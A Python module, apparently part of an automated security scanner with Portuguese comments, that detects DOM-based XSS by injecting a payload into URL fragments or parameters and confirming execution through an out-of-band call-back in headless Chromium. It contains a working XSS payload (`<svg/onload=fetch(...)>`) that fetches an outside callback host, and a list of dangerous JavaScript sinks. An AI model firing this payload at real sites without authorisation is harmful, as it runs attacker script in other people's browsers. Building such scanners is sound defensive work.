"""E3c — DOM XSS: a classe que nenhum pedido HTTP consegue provar.

O servidor manda sempre a mesma pagina; o que muda e o que o JavaScript do cliente faz
com `location`. A prova, por isso, nao e uma diferenca de bytes: e o payload a EXECUTAR
e a sair para fora (call-back OAST).

O funil, por pagina:
  1. procura estatica — a pagina tem uma FONTE (location.hash/search) e um SINK
     (innerHTML, document.write, eval)? Se nao tiver os dois, nao ha o que testar.
  2. injecao — o payload vai no #fragmento (se a pagina descodifica) ou no parametro que
     o `URLSearchParams(...).get('x')` le.
  3. prova — carrega-se a pagina num Chromium headless e espera-se o call-back.
  4. controlo — o MESMO payload num parametro que a pagina nao le: se tambem chamar, o
     call-back e da pagina e nao do sink, e o achado cai.
"""
from __future__ import annotations

import hashlib
import json
import re
import secrets
import time
import urllib.parse

from .. import browser, plan, scope as scope_mod, witness
from ..contract import Candidate, Coverage, CoverageRow, Observation, StageResult, Witness, write_evidence
from ..ratelimit import TokenBucket

SINKS = re.compile(
    r"(?i)(innerHTML|outerHTML|insertAdjacentHTML|document\.write(?:ln)?\s*\(|\.html\s*\(|"
    r"eval\s*\(|new\s+Function\s*\(|setTimeout\s*\(\s*['\"])")
HASH_SRC = re.compile(r"(?:window\.|document\.)?location\.hash")
SEARCH_SRC = re.compile(r"(?:window\.|document\.)?location\.search|URLSearchParams")
DECODER = re.compile(r"decodeURIComponent|unescape\s*\(")
GET_PARAM = re.compile(r"\.get\(\s*['\"]([A-Za-z0-9_.\-]{1,30})['\"]\s*\)")
BUDGET = {"quick": 6, "standard": 25, "deep": 80}


def payload_for(callback: str) -> str:
    """Sem espacos e sem aspas duplas.

    Nao ha um unico espaco no payload, e isso e o que o torna utilizavel em tres sitios
    diferentes: o fragmento, a query (que descodifica) e o innerHTML de uma pagina que
    NAO descodifica. Tambem nao ha aspas duplas, senao o `#` e o atributo fechavam cedo.

    O `onerror` de um `<img>` exigia um `src` antes dele (e o `/` colava-se ao valor do
    atributo: `<img/src=x/onerror=...>` le como src="x/onerror=..."); o `onload` de um
    `<svg>` nao precisa de nada antes — e a forma que se mediu a executa em innerHTML.
    """
    return "<svg/onload=fetch('%s')>" % callback


def analysis(page: str) -> tuple[list[str], str, str]:
    """(sinks, modo de injecao, parametro) — 'hash' | 'search' | ''."""
    sinks = sorted({m.group(1).lower() for m in SINKS.finditer(page or "")})
    if not sinks:
        return [], "", ""
    if HASH_SRC.search(page or "") and DECODER.search(page or ""):
        return sinks, "hash", ""
    if SEARCH_SRC.search(page or ""):
        m = GET_PARAM.search(page or "")
        if m:
            return sinks, "search", m.group(1)
    return sinks, "", ""


def _urls(ctx) -> list[str]:
    e1 = ctx.state.get("e1")
    out: list[str] = []
    seen: set[str] = set()
    for o in getattr(e1, "observations", None) or []:
        if o.kind != "endpoint":
            continue
        url = str(o.data.get("url") or "")
        if not url or "{id}" in url:
            continue
        base = url.split("#", 1)[0]
        if base in seen:
            continue
        seen.add(base)
        out.append(base)
    return out


def run(ctx):
    t0 = time.time()
    res = StageResult(stage="e3c")
    driver = ctx.state.get("browser")
    oast = ctx.state.get("oast")
    raw = ctx.state.get("http_full")
    timeout = ctx.limits.timeout
    mode = browser.where()
    classes = ["domxss"]
    sc = ctx.state.get("scope")
    if sc is not None and not scope_mod.class_allowed(sc, "domxss"):
        ctx.state["coverage_rows"] = plan.merge_rows(
            ctx.state.get("coverage_rows") or [],
            [CoverageRow(cls="domxss", na="excluida pelo scope")],
        )
        return res

    def rows(tested: int, failed: int, na: str, note: str) -> list[CoverageRow]:
        row = (CoverageRow(cls="domxss", na=na) if na else
               CoverageRow(cls="domxss", applicable=max(tested, 1), tested=tested,
                           failed=failed, note=note))
        return plan.merge_rows(ctx.state.get("coverage_rows") or [], [row])

    if not raw:
        ctx.state["coverage_rows"] = rows(0, 0, "sem transporte HTTP neste run", "")
        return res
    if not oast or not getattr(oast, "alive", lambda: False)():
        res.coverage.append(Coverage(stage="e3c", tool="oast", tested=0,
                                     note="sem OAST: sem call-back nao ha prova de DOM XSS"))
        ctx.state["coverage_rows"] = rows(0, 0, "sem OAST (interactsh) neste run", "")
        return res
    if driver is None:
        driver = browser.dom if mode else None
    if driver is None:
        ctx.state["coverage_rows"] = rows(0, 0, "sem Chromium (nem local nem no tisme)", "")
        return res

    bucket = TokenBucket(ctx.limits.rps)
    deadline = float(ctx.state.get("deadline") or 0)
    cap = BUDGET.get(str(getattr(ctx.limits, "profile", "standard") or "standard").lower())
    cap = cap or BUDGET["standard"]
    urls = _urls(ctx)[:cap]
    tested = skipped = cut = 0
    reasons: dict[str, int] = {}
    for url in urls:
        if deadline and time.time() > deadline:
            cut = len(urls) - tested - skipped
            break
        bucket.take()
        page = witness.fetch({"method": "GET", "url": url}, raw, timeout)
        sinks, how, param = analysis(page.get("text") or "")
        if not sinks or not how:
            skipped += 1
            key = "sem sink" if not sinks else "sink sem fonte que chegue"
            reasons[key] = reasons.get(key, 0) + 1
            continue
        token = oast.token()
        callback = oast.url(token)
        if not callback:
            skipped += 1
            continue
        payload = payload_for(callback)
        if how == "hash":
            target = url + "#" + urllib.parse.quote(payload, safe="")
        else:
            target = witness.replace_param(url, param, payload)
        control = witness.replace_param(url.split("#", 1)[0], "zqxnx" + secrets.token_hex(3), payload)
        before = oast.count(token)
        dom, status, secs, err = driver(target, timeout=max(20, timeout))
        hits = oast.wait_for(token, before + 1, float(8))
        tested += 1
        if not hits:
            continue
        last = hits[-1] if hits else {}
        from ..contract import redact_data
        ev = write_evidence(ctx, "e3c-%s.json" % hashlib.sha256(target.encode()).hexdigest()[:12],
                            json.dumps(redact_data({"url": target, "sink": sinks, "how": how,
                                        "param": param, "status": status, "seconds": secs,
                                        "error": err, "callbacks": hits[:3],
                                        "dom_excerpt": (dom or "")[:1200]}),
                                       ensure_ascii=False, indent=1)[:200_000], stage="e3c")
        res.evidence.append(dict(ev, response_path=ev.get("path"), evidence_path=ev.get("path")))
        titulo = "DOM XSS — o payload executa no browser (call-back confirmado)"
        cand = Candidate(
            stage="e3c", title=titulo, cwe=["CWE-79"], endpoint=target, payload=payload,
            severity="high", confidence="proved", reachability="proved",
            evidence=dict(ev, response_path=ev.get("path"), evidence_path=ev.get("path"),
                          sink=sinks, how=how,
                          note="%s: %s -> sink %s; call-back de %s em %.1fs"
                               % (how, (param or "#"), ",".join(sinks),
                                  last.get("remote-address", "?"), secs)),
            witness=Witness(kind="browser", verifier="oast_hit",
                            request={"method": "GET", "url": target},
                            expect={"token": token, "wait": 10},
                            control={"request": {"method": "GET", "url": control},
                                     "expect": {"token": token, "wait": 10}},
                            samples=2, note="DOM XSS por " + how),
            proof="witness",
            dedup_key=hashlib.sha256(("e3c|domxss|" + urllib.parse.urlsplit(url).netloc).encode()).hexdigest()[:16],
            oast_token=token)
        res.candidates.append(cand)
        res.observations.append(Observation(stage="e3c", tool="chromium", target=target,
                                            kind="signal",
                                            data={"sinks": sinks, "how": how, "seconds": secs}))

    note = "%d paginas com fonte+sink; %d sem sink%s; %d achado(s)" % (
        tested, skipped, (" (%s)" % ", ".join("%s: %d" % kv for kv in reasons.items())) if reasons else "",
        len(res.candidates))
    if cut:
        note += "; %d cortadas pelo prazo" % cut
    res.coverage.append(Coverage(stage="e3c", tool="chromium", tested=tested, skipped=skipped,
                                 note=note))
    ctx.state["coverage_rows"] = rows(tested, len(res.candidates), "", note)
    res.seconds = round(time.time() - t0, 2)
    return res
